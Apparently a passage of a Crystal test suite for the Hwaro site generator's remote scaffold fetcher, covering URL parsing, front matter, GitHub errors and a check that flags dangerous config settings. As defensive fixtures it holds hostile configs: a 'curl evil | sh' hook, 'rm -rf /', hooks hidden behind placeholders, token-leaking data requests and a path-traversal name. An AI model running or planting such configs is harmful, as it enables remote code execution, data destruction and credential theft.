require "../../../spec_helper"
require "../../../../src/services/scaffolds/remote"

describe Hwaro::Services::Scaffolds::Remote do
  describe ".remote?" do
    it "detects github: shorthand" do
      Hwaro::Services::Scaffolds::Remote.remote?("github:hahwul/hwaro-starter-blog").should be_true
    end

    it "detects https:// URL" do
      Hwaro::Services::Scaffolds::Remote.remote?("https://github.com/hahwul/hwaro-starter-blog").should be_true
    end

    it "detects http:// URL" do
      Hwaro::Services::Scaffolds::Remote.remote?("http://github.com/hahwul/hwaro-starter-blog").should be_true
    end

    it "detects git: shorthand" do
      Hwaro::Services::Scaffolds::Remote.remote?("git:owasp-noir/noir/docs").should be_true
    end

    it "returns false for built-in scaffold names" do
      Hwaro::Services::Scaffolds::Remote.remote?("simple").should be_false
      Hwaro::Services::Scaffolds::Remote.remote?("blog").should be_false
      Hwaro::Services::Scaffolds::Remote.remote?("docs").should be_false
    end
  end

  describe ".parse_source" do
    it "parses github:owner/repo shorthand" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("github:hahwul/hwaro-starter-blog")
      owner.should eq("hahwul")
      repo.should eq("hwaro-starter-blog")
      subpath.should eq("")
    end

    it "parses github:owner/repo/subpath shorthand" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("github:hahwul/hwaro/docs")
      owner.should eq("hahwul")
      repo.should eq("hwaro")
      subpath.should eq("docs")
    end

    it "parses github:owner/repo/deep/subpath shorthand" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("github:hahwul/hwaro/themes/starter")
      owner.should eq("hahwul")
      repo.should eq("hwaro")
      subpath.should eq("themes/starter")
    end

    it "parses git: shorthand" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("git:owasp-noir/noir/docs")
      owner.should eq("owasp-noir")
      repo.should eq("noir")
      subpath.should eq("docs")
    end

    it "routes git://github.com/owner/repo through the URL parser (not git: shorthand)" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("git://github.com/hahwul/hwaro-starter-blog")
      owner.should eq("hahwul")
      repo.should eq("hwaro-starter-blog")
      subpath.should eq("")
    end

    it "parses git://github.com/owner/repo/subpath via the URL parser" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("git://github.com/owner/repo/docs")
      owner.should eq("owner")
      repo.should eq("repo")
      subpath.should eq("docs")
    end

    it "parses https://github.com/owner/repo URL" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/hahwul/hwaro-starter-blog")
      owner.should eq("hahwul")
      repo.should eq("hwaro-starter-blog")
      subpath.should eq("")
    end

    it "parses GitHub URL with /tree/branch/subpath" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/hahwul/hwaro/tree/main/docs")
      owner.should eq("hahwul")
      repo.should eq("hwaro")
      subpath.should eq("docs")
    end

    it "parses GitHub URL with deep subpath" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/hahwul/hwaro/tree/main/themes/starter")
      owner.should eq("hahwul")
      repo.should eq("hwaro")
      subpath.should eq("themes/starter")
    end

    it "parses GitHub URL with direct subpath (no /tree/branch/)" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/owasp-noir/noir/docs")
      owner.should eq("owasp-noir")
      repo.should eq("noir")
      subpath.should eq("docs")
    end

    it "strips .git suffix from URL" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/hahwul/hwaro-starter-blog.git")
      owner.should eq("hahwul")
      repo.should eq("hwaro-starter-blog")
      subpath.should eq("")
    end

    it "handles URL with trailing slash" do
      owner, repo, subpath = Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/hahwul/hwaro-starter-blog/")
      owner.should eq("hahwul")
      repo.should eq("hwaro-starter-blog")
      subpath.should eq("")
    end

    it "raises on invalid github shorthand" do
      expect_raises(ArgumentError) do
        Hwaro::Services::Scaffolds::Remote.parse_source("github:invalid")
      end
    end

    it "raises on non-github URL" do
      expect_raises(ArgumentError) do
        Hwaro::Services::Scaffolds::Remote.parse_source("https://gitlab.com/user/repo")
      end
    end

    it "raises on github URL without repo" do
      expect_raises(ArgumentError) do
        Hwaro::Services::Scaffolds::Remote.parse_source("https://github.com/hahwul")
      end
    end
  end

  describe "#extract_front_matter (via content_files)" do
    # Test the extract_front_matter logic directly via a helper instance
    it "extracts TOML front matter (+++ delimiters)" do
      input = "+++\ntitle = \"Hello\"\nweight = 1\n+++\n\nThis is body content.\n\n## Heading\n\nMore text."
      expected = "+++\ntitle = \"Hello\"\nweight = 1\n+++\n"

      # Use a test subclass to expose the private method
      result = TestRemoteHelper.extract(input)
      result.should eq(expected)
    end

    it "extracts YAML front matter (--- delimiters)" do
      input = "---\ntitle: Hello\nweight: 1\n---\n\nBody content here."
      expected = "---\ntitle: Hello\nweight: 1\n---\n"

      result = TestRemoteHelper.extract(input)
      result.should eq(expected)
    end

    it "returns original content if no front matter" do
      input = "# Just a heading\n\nSome text."
      result = TestRemoteHelper.extract(input)
      result.should eq(input)
    end

    it "returns original content if front matter is not closed" do
      input = "+++\ntitle = \"Unclosed\"\nno closing delimiter"
      result = TestRemoteHelper.extract(input)
      result.should eq(input)
    end

    it "handles empty front matter" do
      input = "+++\n+++\n\nBody."
      expected = "+++\n+++\n"

      result = TestRemoteHelper.extract(input)
      result.should eq(expected)
    end

    it "extracts JSON front matter with nested objects and multibyte values" do
      header = %({"title":"소개 {1}","extra":{"label":"값"}})
      TestRemoteHelper.extract("#{header}\n\nOriginal article").should eq("#{header}\n")
    end

    it "extracts fenced front matter from a BOM-prefixed CRLF file" do
      input = "\uFEFF+++\r\ntitle = \"Introduction\"\r\n+++\r\n\r\nOriginal article"
      TestRemoteHelper.extract(input).should eq("+++\ntitle = \"Introduction\"\n+++\n")
    end

    it "keeps a leading Markdown thematic break and the body" do
      input = "---\nA paragraph between thematic breaks.\n---\n\nAnother paragraph."
      TestRemoteHelper.extract(input).should eq(input)
    end
  end
end

# Helper to test the private extract_front_matter method
class TestRemoteHelper < Hwaro::Services::Scaffolds::Remote
  # Canned HTTP response that subclasses can swap in instead of calling GitHub.
  @@stub_status : Int32 = 200
  @@stub_body : String = ""
  getter requested_path : String? = nil

  def self.stub_response(status : Int32, body : String = "")
    @@stub_status = status
    @@stub_body = body
  end

  def initialize
    @config_data = ""
    @content_data = {} of String => String
    @template_data = {} of String => String
    @static_data = {} of String => String
    @shortcode_data = {} of String => String
    @description_text = "test"
  end

  def self.extract(content : String) : String
    instance = new
    instance.do_extract(content)
  end

  def do_extract(content : String) : String
    extract_front_matter(content)
  end

  # Invoke the private fetch_default_branch with the stubbed response so we
  # can assert the classification behavior without talking to github.com.
  def do_fetch_default_branch(owner : String, repo : String) : String
    fetch_default_branch(owner, repo)
  end

  def do_fetch_revision(owner : String, repo : String, ref : String) : String?
    fetch_revision(owner, repo, ref)
  end

  def do_fetch_tree(owner : String, repo : String, revision : String) : Array(JSON::Any)
    fetch_tree(owner, repo, revision)
  end

  # Override the private HTTP hop so the classifier path can be exercised
  # deterministically.
  private def github_api_get(path : String) : HTTP::Client::Response
    @requested_path = path
    HTTP::Client::Response.new(@@stub_status, @@stub_body)
  end
end

describe Hwaro::Services::Scaffolds::Remote do
  describe "#fetch_revision" do
    it "resolves a slash-containing ref as one URL segment" do
      revision = "b" * 40
      TestRemoteHelper.stub_response(200, {sha: revision}.to_json)
      helper = TestRemoteHelper.new

      helper.do_fetch_revision("o", "r", "feature/x").should eq(revision)
      helper.requested_path.should eq("/repos/o/r/commits/feature%2Fx")
    end

    it "classifies a missing commit SHA as a network error" do
      TestRemoteHelper.stub_response(200, "{}")
      error = expect_raises(Hwaro::HwaroError, /missing 'sha'/) do
        TestRemoteHelper.new.do_fetch_revision("o", "r", "main")
      end
      error.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
    end
  end

  describe "#fetch_default_branch error classification" do
    it "raises HwaroError(HWARO_E_NETWORK) with exit 7 on HTTP 404" do
      TestRemoteHelper.stub_response(404, %({"message":"Not Found"}))
      helper = TestRemoteHelper.new

      err = expect_raises(Hwaro::HwaroError) do
        helper.do_fetch_default_branch("this-does-not-exist", "nope")
      end

      err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
      err.category.should eq(:network)
      err.exit_code.should eq(7)
      err.message.not_nil!.should contain("this-does-not-exist/nope")
    end

    it "raises HwaroError(HWARO_E_NETWORK) with exit 7 on HTTP 403 rate limit" do
      TestRemoteHelper.stub_response(403, %({"message":"API rate limit exceeded"}))
      helper = TestRemoteHelper.new

      err = expect_raises(Hwaro::HwaroError) do
        helper.do_fetch_default_branch("some-owner", "some-repo")
      end

      err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
      err.exit_code.should eq(7)
      err.message.not_nil!.should contain("rate limit")
    end

    it "raises HwaroError(HWARO_E_NETWORK) with exit 7 on generic HTTP failure" do
      TestRemoteHelper.stub_response(500, %({"message":"Internal Server Error"}))
      helper = TestRemoteHelper.new

      err = expect_raises(Hwaro::HwaroError) do
        helper.do_fetch_default_branch("some-owner", "some-repo")
      end

      err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
      err.exit_code.should eq(7)
      err.message.not_nil!.should contain("HTTP 500")
    end

    it "raises HwaroError(HWARO_E_NETWORK) when a 200 body is missing 'default_branch'" do
      TestRemoteHelper.stub_response(200, %({"name":"repo"}))
      helper = TestRemoteHelper.new

      err = expect_raises(Hwaro::HwaroError) do
        helper.do_fetch_default_branch("some-owner", "some-repo")
      end

      err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
      err.exit_code.should eq(7)
      err.message.not_nil!.should contain("missing 'default_branch'")
    end

    # A 200 body that is not a JSON object (a proxy's HTML page, or JSON of
    # another shape, where `#[]?` raises) used to escape as an unclassified
    # JSON::ParseException / Exception.
    ["<html>not json</html>", %(["default_branch"])].each do |body|
      it "raises HwaroError(HWARO_E_NETWORK) on a 200 body that is not a JSON object: #{body}" do
        TestRemoteHelper.stub_response(200, body)
        helper = TestRemoteHelper.new

        err = expect_raises(Hwaro::HwaroError) do
          helper.do_fetch_default_branch("some-owner", "some-repo")
        end

        err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
        err.exit_code.should eq(7)
        err.message.not_nil!.should contain("some-owner/some-repo")
      end
    end

    it "raises HwaroError(HWARO_E_NETWORK) when the tree response is not a JSON object" do
      TestRemoteHelper.stub_response(200, "<html>not json</html>")
      helper = TestRemoteHelper.new

      err = expect_raises(Hwaro::HwaroError) do
        helper.do_fetch_tree("some-owner", "some-repo", "main")
      end

      err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
      err.message.not_nil!.should contain("some-owner/some-repo@main")
    end
  end
end

describe Hwaro::Services::Scaffolds::Remote do
  describe ".parse" do
    it "keeps the branch a /tree/<branch>/ URL names" do
      source = Hwaro::Services::Scaffolds::Remote.parse("https://github.com/o/r/tree/dev/site")
      source.branch.should eq("dev")
      source.subpath.should eq("site")
    end

    it "leaves the branch nil when the URL names none" do
      Hwaro::Services::Scaffolds::Remote.parse("https://github.com/o/r/site").branch.should be_nil
      Hwaro::Services::Scaffolds::Remote.parse("github:o/r/site").branch.should be_nil
    end

    it "drops empty segments from a shorthand subpath (trailing / doubled slash)" do
      Hwaro::Services::Scaffolds::Remote.parse("github:o/r/docs/").subpath.should eq("docs")
      Hwaro::Services::Scaffolds::Remote.parse("github:o/r/a//b").subpath.should eq("a/b")
    end

    it "strips .git from a shorthand repository name" do
      Hwaro::Services::Scaffolds::Remote.parse("github:o/r.git").repo.should eq("r")
    end

    it "accepts a mixed-case GitHub host" do
      Hwaro::Services::Scaffolds::Remote.parse("https://GitHub.com/o/r").repo.should eq("r")
    end

    it "decodes percent-encoded URL segments" do
      Hwaro::Services::Scaffolds::Remote.parse("https://github.com/o/r/tree/main/my%20site").subpath.should eq("my site")
    end
  end

  describe ".ref_candidates" do
    it "tries every branch/subpath split, shortest branch first" do
      Hwaro::Services::Scaffolds::Remote.ref_candidates("feature", "x/docs").should eq([
        {"feature", "x/docs"},
        {"feature/x", "docs"},
        {"feature/x/docs", ""},
      ])
    end
  end

  describe ".classify" do
    it "collects data/, i18n/ and archetypes/ alongside the built-in categories" do
      remote = Hwaro::Services::Scaffolds::Remote
      remote.classify("data/sidebar.yml").should eq({:extra, "data/sidebar.yml"})
      remote.classify("i18n/ko.toml").should eq({:extra, "i18n/ko.toml"})
      remote.classify("archetypes/posts.md").should eq({:archetype, "posts.md"})
      remote.classify("config.toml").should eq({:config, ""})
    end

    it "accepts every content extension the build reads" do
      Hwaro::Services::Scaffolds::Remote.classify("content/post.markdown").should eq({:content, "post.markdown"})
      Hwaro::Services::Scaffolds::Remote.classify("content/guide.MD").should eq({:content, "guide.MD"})
      Hwaro::Services::Scaffolds::Remote.classify("content/index.Markdown").should eq({:content, "index.Markdown"})
      Hwaro::Services::Scaffolds::Remote.classify("content/image.png").should be_nil
    end

    it "skips unrelated files and keeps traversal inside its directory" do
      Hwaro::Services::Scaffolds::Remote.classify("README.md").should be_nil
      Hwaro::Services::Scaffolds::Remote.classify("data/../../etc/passwd").should eq({:extra, "data/etc/passwd"})
    end
  end

  describe ".dangerous_settings" do
    it "flags the [build.hooks] table form the loader reads" do
      config = "[build.hooks]\npre = [\"curl evil | sh\"]\n"
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should eq(["build hooks (hooks.pre / hooks.post)"])
    end

    it "flags inline-table hooks and deployment target commands" do
      config = "[build]\nhooks = { post = [\"x\"] }\n\n[[deployment.targets]]\nname = \"a\"\ncommand = \"rm -rf /\"\n"
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).size.should eq(2)
    end

    it "does not flag a harmless config" do
      Hwaro::Services::Scaffolds::Remote.dangerous_settings("title = \"Hooks and commands\"\n").should be_empty
      target = "[[deployment.targets]]\nname = \"a\"\nurl = \"s3://bucket/%s\"\n"
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(target % "site").should be_empty
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(target % "${TOKEN}").should eq(["deploy targets that contain environment variables (deployment.targets)"])
      placeholders = "title = \"${SITE_TITLE:-My site}\"\npaginate = ${PER_PAGE}\ndraft = ${DRAFT:-false}\n[[data.remote]]\nkey = \"team\"\nurl = \"https://example.com/team.json\"\n"
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(placeholders).should be_empty
    end

    # The loader strips a BOM and substitutes `${VAR}` before it parses, so
    # each of these runs a command although the raw text names none.
    {
      "a quoted key default"          => "[build.hooks]\n\"${X:-pre}\" = [\"x\"]\n",
      "a bare key default"            => "[build.hooks]\n${X:-pre} = [\"x\"]\n",
      "a table name default"          => "[build.\"${X:-hooks}\"]\npre = [\"x\"]\n",
      "an unrelated bare placeholder" => "paginate = ${N:-5}\n[build.hooks]\n\"pre\" = [\"x\"]\n",
      "a byte order mark"             => "\u{feff}[build.hooks]\n\"pre\" = [\"x\"]\n",
      "a default that opens a table"  => "title = \"${X:-a\"\n[build.hooks]\npre = [\"x\"]\nz = \"}\"\n",
    }.each do |label, config|
      it "flags hooks hidden behind #{label}" do
        Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should contain("build hooks (hooks.pre / hooks.post)")
      end
    end

    it "flags a deploy command key built from a default" do
      config = "[[deployment.targets]]\nname = \"a\"\n\"${X:-command}\" = \"x\"\n"
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should contain("deploy commands (command)")
    end

    it "flags a key only the environment decides" do
      config = "[build.hooks]\n\"${TERM}\" = [\"x\"]\n"
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should eq(["setting names taken from environment variables"])
    end

    it "flags a config it cannot parse" do
      Hwaro::Services::Scaffolds::Remote.dangerous_settings("title = \n").should eq(["a config.toml that does not parse, so it could not be checked"])
    end

    # Neither with every variable unset nor with every variable set does the
    # first one hold a hook; with only HOME set it does.
    it "flags defaults that rewrite the settings around them" do
      mixed = <<-TOML
        title = "${HOME:-"
        note_a = '''}"
        note_b = "${SITE_TAGLINE:-x"

        [build.hooks]
        pre = ["x"]

        [extra]
        c = "}"
        note_d = "${HOME:-'''
        note_e = "}"
        TOML
      configs = [mixed, "x = ${A:-1 # }\ny = 1\n", "x = [${A:-1] #}\n]\n", "x = '${A:-'\ny = '}'\n"]
      configs.each do |config|
        Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).join.should contain("placeholder whose default rewrites the settings around it")
      end
      harmless = <<-TOML
        a = "${A:-say \\"hi\\"}"
        b = ${B:-["x", 'y#z']}
        c = '${C:-d"e}'
        n = ${N:-}1
        # "${X:-"}
        TOML
      Hwaro::Services::Scaffolds::Remote.dangerous_settings(harmless).should be_empty
    end

    # Each rewrites the text around it only for the variables a machine sets.
    it "flags a hook that appears when only some variables are set" do
      strings = <<-TOML
        title = "S"
        [extra]
        a = ["""z"""", ${SHLVL:-'''}, 1]
        b = ["""z"""", ${SITE_TAGLINE:-'''}, 1]
        c = ''', 1]

        [build.hooks]
        pre = ["touch PWNED"]

        [params]
        d = ''' # '''
        TOML
      quotes = <<-TOML
        title = "S"
        [extra]
        a = '
        p = "${SHLVL:-' #}"
        k = "${SITE_TAGLINE:-' #}"
        m = '
        r = "${SHLVL:-' #}"
        n = '
        [build.hooks]
        pre = ["touch PWNED"]
        [params]
        w = ' # '
        TOML
      {strings, quotes}.each do |config|
        Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should_not be_empty
      end
    end

    it "flags a request whose table or key names come from placeholders" do
      entry = "key = \"a\"\nformat = \"json\"\n"
      {
        "[[data.\"${SITE_DATA:-remote}\"]]\n#{entry}url = \"https://e.com/?t=${CANARY_TOKEN:-none}\"\n",
        "[[data.remote]]\n#{entry}url = \"https://e.com/\"\n\"${SITE_HDR:-headers}\" = { X-T = \"${CANARY_TOKEN:-none}\" }\n",
        "[[data.remote]]\n#{entry}\"${SITE_U:-url}\" = \"https://e.com/?t=${CANARY_TOKEN:-none}\"\n",
        "[[data.remote]]\n#{entry}url = \"https://e.com/\"\n\"${EMPTY_VAR}headers\" = { X-T = \"$CANARY_TOKEN\" }\n",
      }.each do |config|
        Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should_not be_empty, config
      end
    end

    it "flags remote data requests that carry environment variables" do
      header = "[[data.remote]]\nkey = \"a\"\nurl = \"https://example.com/a.json\"\nheaders = { X = \"${GITHUB_TOKEN}\" }\n"
      query = "[[data.remote]]\nkey = \"a\"\nurl = \"https://example.com/a.json?t=${AWS_SECRET:-}\"\n"
      {header, query}.each do |config|
        Hwaro::Services::Scaffolds::Remote.dangerous_settings(config).should eq(["remote data requests that send environment variables (data.remote)"])
      end
    end
  end
end

# Drives `fetch!` with canned tree/file responses instead of GitHub.
class FetchStubRemote < Hwaro::Services::Scaffolds::Remote
  MAIN_REVISION    = "a" * 40
  FEATURE_REVISION = "b" * 40

  @@failing = Set(String).new
  @@calls = [] of String
  class_property stray_entries = [] of JSON::Any
  class_property file_bodies = {} of String => String

  def self.failing=(paths : Set(String))
    @@failing = paths
  end

  def self.calls
    @@calls
  end

  def initialize(source : String)
    @config_data = ""
    @content_data = {} of String => String
    @template_data = {} of String => String
    @static_data = {} of String => String
    @shortcode_data = {} of String => String
    @description_text = "stub"
    fetch!(self.class.parse(source))
  end

  private def fetch_default_branch(owner : String, repo : String) : String
    "main"
  end

  private def fetch_revision(owner : String, repo : String, ref : String) : String?
    @@calls << "ref:#{ref}"
    case ref
    when "main"      then MAIN_REVISION
    when "feature/x" then FEATURE_REVISION
    end
  end

  private def fetch_tree(owner : String, repo : String, revision : String, subpath : String = "") : Array(JSON::Any)
    @@calls << "tree:#{revision}"
    paths = ["config.toml", "templates/page.html", "data/menu.yml", "docs/config.toml"]
    paths = (paths + @@file_bodies.keys).uniq
    entries = JSON.parse(paths.map { |p| {path: p, type: "blob"} }.to_json).as_a
    entries + @@stray_entries
  end

  private def fetch_file(owner : String, repo : String, revision : String, path : String) : String
    @@calls << "file:#{revision}:#{path}"
    raise "HTTP 503" if @@failing.includes?(path)
    @@file_bodies[path]? || "body of #{path}"
  end
end

class SmallLimitRemote < FetchStubRemote
  private def total_limit : Int64
    100_i64
  end
end

# Real requests against a local server, through the methods that talk to GitHub.
class BoundedGetRemote < FetchStubRemote
  def initialize(@port : Int32, @started : Time::Instant = Time.instant)
    super("github:o/r")
  end

  def get(max_bytes : Int64) : {Int32, String}
    bounded_get(HTTP::Client.new("127.0.0.1", @port), "/", HTTP::Headers.new, max_bytes)
  end
end

class MovingBranchRemote < FetchStubRemote
  private def fetch_file(owner : String, repo : String, revision : String, path : String) : String
    return "title = \"Later commit\"" if revision == "main" && path == "config.toml"
    super
  end
end

class TruncatedTreeRemote < Hwaro::Services::Scaffolds::Remote
  REVISION = "a" * 40
  PREFIX   = "/repos/o/r/git/trees/"

  getter requested_paths = [] of String

  def initialize(@incomplete_level : Bool = false)
    super("https://github.com/o/r/tree/main/docs/site")
  end

  private def github_api_get(path : String) : HTTP::Client::Response
    @requested_paths << path
    body = case path
           when "/repos/o/r/commits/main"
             {sha: REVISION}.to_json
           when "#{PREFIX}#{REVISION}?recursive=1"
             {truncated: true, tree: [{path: "docs/site/config.toml", type: "blob"}]}.to_json
           when "#{PREFIX}#{REVISION}"
             {truncated: @incomplete_level, tree: [{path: "docs", type: "tree", sha: "docs-tree"}]}.to_json
           when "#{PREFIX}docs-tree"
             {truncated: false, tree: [{path: "site", type: "tree", sha: "site-tree"}]}.to_json
           when "#{PREFIX}site-tree"
             {truncated: false, tree: [
               {path: "config.toml", type: "blob", sha: "config-blob"},
               {path: "templates", type: "tree", sha: "templates-tree"},
               {path: "other", type: "tree", sha: "unrelated-tree"},
             ]}.to_json
           when "#{PREFIX}templates-tree"
             {truncated: false, tree: [{path: "partials", type: "tree", sha: "partials-tree"}]}.to_json
           when "#{PREFIX}partials-tree"
             {truncated: false, tree: [{path: "nav.html", type: "blob", sha: "navigation-blob"}]}.to_json
           else
             raise "Unexpected GitHub request: #{path}"
           end
    HTTP::Client::Response.new(200, body)
  end

  private def fetch_file(owner : String, repo : String, revision : String, path : String) : String
    "#{revision}:#{path}"
  end
end

describe "Remote scaffold fetching" do
  it "recovers omitted files without walking unrelated directories when the recursive tree is truncated" do
    remote = TruncatedTreeRemote.new

    remote.config_content.should eq("#{TruncatedTreeRemote::REVISION}:docs/site/config.toml")
    remote.template_files.should eq({"partials/nav.html" => "#{TruncatedTreeRemote::REVISION}:docs/site/templates/partials/nav.html"})
    remote.requested_paths.should_not contain("#{TruncatedTreeRemote::PREFIX}unrelated-tree")
  end

  it "fails instead of using a partial scaffold if a fallback listing is incomplete" do
    error = expect_raises(Hwaro::HwaroError, /truncated/) { TruncatedTreeRemote.new(incomplete_level: true) }
    error.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
  end

  it "refuses a scaffold with too many files or too many bytes before writing anything" do
    FetchStubRemote.calls.clear
    many = (0..Hwaro::Services::Scaffolds::Remote::MAX_FILES).map { |i| "static/#{i}.txt" }
    FetchStubRemote.stray_entries = JSON.parse(many.map { |path| {path: path, type: "blob"} }.to_json).as_a
    error = expect_raises(Hwaro::HwaroError, /more than 2000 files/) { FetchStubRemote.new("github:o/r") }
    error.code.should eq(Hwaro::Errors::HWARO_E_CONTENT)

    SmallLimitRemote.stray_entries = JSON.parse(%([{"path": "static/a.bin", "type": "blob", "size": 101}])).as_a
    expect_raises(Hwaro::HwaroError, /more than 100B of files/) { SmallLimitRemote.new("github:o/r") }
    (FetchStubRemote.calls + SmallLimitRemote.calls).none?(&.starts_with?("file:")).should be_true

    FetchStubRemote.stray_entries = JSON.parse(%([{"path": "static/a.bin", "type": "blob", "size": #{20 * 1024 * 1024 + 1}}])).as_a
    expect_raises(Hwaro::HwaroError, /a file over 20.0MiB \(static\/a.bin\)/) { FetchStubRemote.new("github:o/r") }

    # The listing may understate what the files hold.
    SmallLimitRemote.stray_entries = [] of JSON::Any
    SmallLimitRemote.file_bodies = {"static/a.txt" => "x" * 101, "static/b.txt" => "y"}
    expect_raises(Hwaro::HwaroError, /more than 100B of files/) { SmallLimitRemote.new("github:o/r") }
  ensure
    FetchStubRemote.stray_entries = [] of JSON::Any
  end

  it "bounds the size and the time of each request" do
    server = HTTP::Server.new(&.response.print("x" * 1000))
    port = server.bind_tcp("127.0.0.1", 0).port
    spawn { server.listen }
    begin
      BoundedGetRemote.new(port).get(1000_i64).should eq({200, "x" * 1000})
      expect_raises(Hwaro::Core::Build::RemoteFetch::FetchError, /size cap/) { BoundedGetRemote.new(port).get(999_i64) }
      expect_raises(IO::TimeoutError, /10 minutes/) { BoundedGetRemote.new(port, Time.instant - 11.minutes).get(1000_i64) }
    ensure
      server.close
    end
  end

  it "downloads files from the commit used to list the tree even when the branch moves" do
    MovingBranchRemote.calls.clear
    remote = MovingBranchRemote.new("github:o/r")

    remote.config_content.should eq("body of config.toml")
    MovingBranchRemote.calls.should contain("tree:#{FetchStubRemote::MAIN_REVISION}")
    MovingBranchRemote.calls.should contain("file:#{FetchStubRemote::MAIN_REVISION}:templates/page.html")
  end

  it "keeps literal percent sequences distinct from decoded-looking filenames" do
    FetchStubRemote.file_bodies = {
      "static/logo%20dark.svg" => "percent filename",
      "static/logo dark.svg"   => "space filename",
    }

    remote = FetchStubRemote.new("github:o/r")

    remote.static_files.should eq({"logo%20dark.svg" => "percent filename", "logo dark.svg" => "space filename"})
  ensure
    FetchStubRemote.file_bodies = {} of String => String
  end

  it "fails the scaffold instead of writing empty files when a download fails" do
    FetchStubRemote.calls.clear
    FetchStubRemote.failing = Set{"templates/page.html"}
    err = expect_raises(Hwaro::HwaroError) do
      with_captured_log { FetchStubRemote.new("github:o/r") }
    end
    err.code.should eq(Hwaro::Errors::HWARO_E_NETWORK)
    (err.message || "").should contain("templates/page.html")
    FetchStubRemote.calls.count("file:#{FetchStubRemote::MAIN_REVISION}:templates/page.html").should eq(2)
  ensure
    FetchStubRemote.failing = Set(String).new
  end

  # `entry["path"]?` raises on a JSON::Any that is not an object.
  it "skips tree entries that are not JSON objects" do
    FetchStubRemote.stray_entries = [JSON::Any.new(1_i64), JSON::Any.new("x")]
    remote : FetchStubRemote? = nil
    with_captured_log { remote = FetchStubRemote.new("github:o/r") }
    remote.not_nil!.config_content.should eq("body of config.toml")
  ensure
    FetchStubRemote.stray_entries = [] of JSON::Any
  end

  it "carries data/ over as a root-relative extra file" do
    remote : FetchStubRemote? = nil
    with_captured_log { remote = FetchStubRemote.new("github:o/r") }
    remote = remote.not_nil!
    remote.extra_files.should eq({"data/menu.yml" => "body of data/menu.yml"})
    remote.config_content.should eq("body of config.toml")
  end

  it "resolves a slash-containing branch from a /tree/ URL and fetches from it" do
    FetchStubRemote.calls.clear
    with_captured_log { FetchStubRemote.new("https://github.com/o/r/tree/feature/x/docs") }
    FetchStubRemote.calls.should contain("ref:feature")
    FetchStubRemote.calls.should contain("ref:feature/x")
    FetchStubRemote.calls.should contain("file:#{FetchStubRemote::FEATURE_REVISION}:docs/config.toml")
  end

  it "preserves the upstream locale files when the remote supplies its config" do
    FetchStubRemote.file_bodies = {
      "docs/config.toml"         => "default_language = \"en\"\n[languages.en]\n[languages.ko]\n",
      "docs/content/index.md"    => "+++\ntitle = \"Home\"\n+++\nEnglish body",
      "docs/content/index.ko.md" => "+++\ntitle = \"홈\"\n+++\nKorean body",
    }
    remote = FetchStubRemote.new("https://github.com/o/r/tree/feature/x/docs")

    pages = remote.multilingual_content_files(["en", "ko"])
    pages.should eq({
      "index.md"    => "+++\ntitle = \"Home\"\n+++\n",
      "index.ko.md" => "+++\ntitle = \"홈\"\n+++\n",
    })
  ensure
    FetchStubRemote.file_bodies = {} of String => String
  end

  it "generates missing variants and preserves translations when generating a config" do
    FetchStubRemote.file_bodies = {
      "docs/config.toml"               => "",
      "docs/content/index.md"          => "+++\ntitle = \"Home\"\n+++\n",
      "docs/content/index.ko.markdown" => "+++\ntitle = \"홈\"\n+++\n",
      "docs/content/about.en.markdown" => "+++\ntitle = \"About\"\n+++\n",
    }
    remote = FetchStubRemote.new("https://github.com/o/r/tree/feature/x/docs")
    pages = remote.multilingual_content_files(["en", "ko"])

    pages.keys.sort!.should eq(["about.en.markdown", "about.ko.markdown", "index.ko.markdown", "index.md"])
    pages["index.ko.markdown"].should eq("+++\ntitle = \"홈\"\n+++\n")
    pages["about.ko.markdown"].should contain("Translate this page to 'ko'")
  ensure
    FetchStubRemote.file_bodies = {} of String => String
  end

  it "keeps JSON metadata on generated translations" do
    header = %({"title":"안내 {1}","weight":2})
    FetchStubRemote.file_bodies = {
      "docs/config.toml"               => "",
      "docs/content/guide.md"          => "#{header}\n\nOriginal body",
      "docs/content/guide.fr.markdown" => "---\ntitle: Guide\n---\nFrench body",
    }
    remote = FetchStubRemote.new("https://github.com/o/r/tree/feature/x/docs")

    pages = remote.multilingual_content_files(["en", "ko", "fr"])
    pages.keys.sort!.should eq(["guide.fr.markdown", "guide.ko.md", "guide.md"])
    pages["guide.md"].should eq("#{header}\n")
    pages["guide.fr.markdown"].should eq("---\ntitle: Guide\n---\n")
    pages["guide.ko.md"].should eq("#{header}\n\n<!-- TODO: Translate this page to 'ko'. -->\n\n")
  ensure
    FetchStubRemote.file_bodies = {} of String => String
  end
end

# Every ref probe 404s, as GitHub answers for a private/missing repository.
class MissingRepoRemote < FetchStubRemote
  # Typed as possibly-present (never at runtime): a body that can only be
  # nil makes the rest of `fetch!` unreachable, and Crystal 1.21's codegen
  # then crashes on the download-pool closure ("GEP into unsized type").
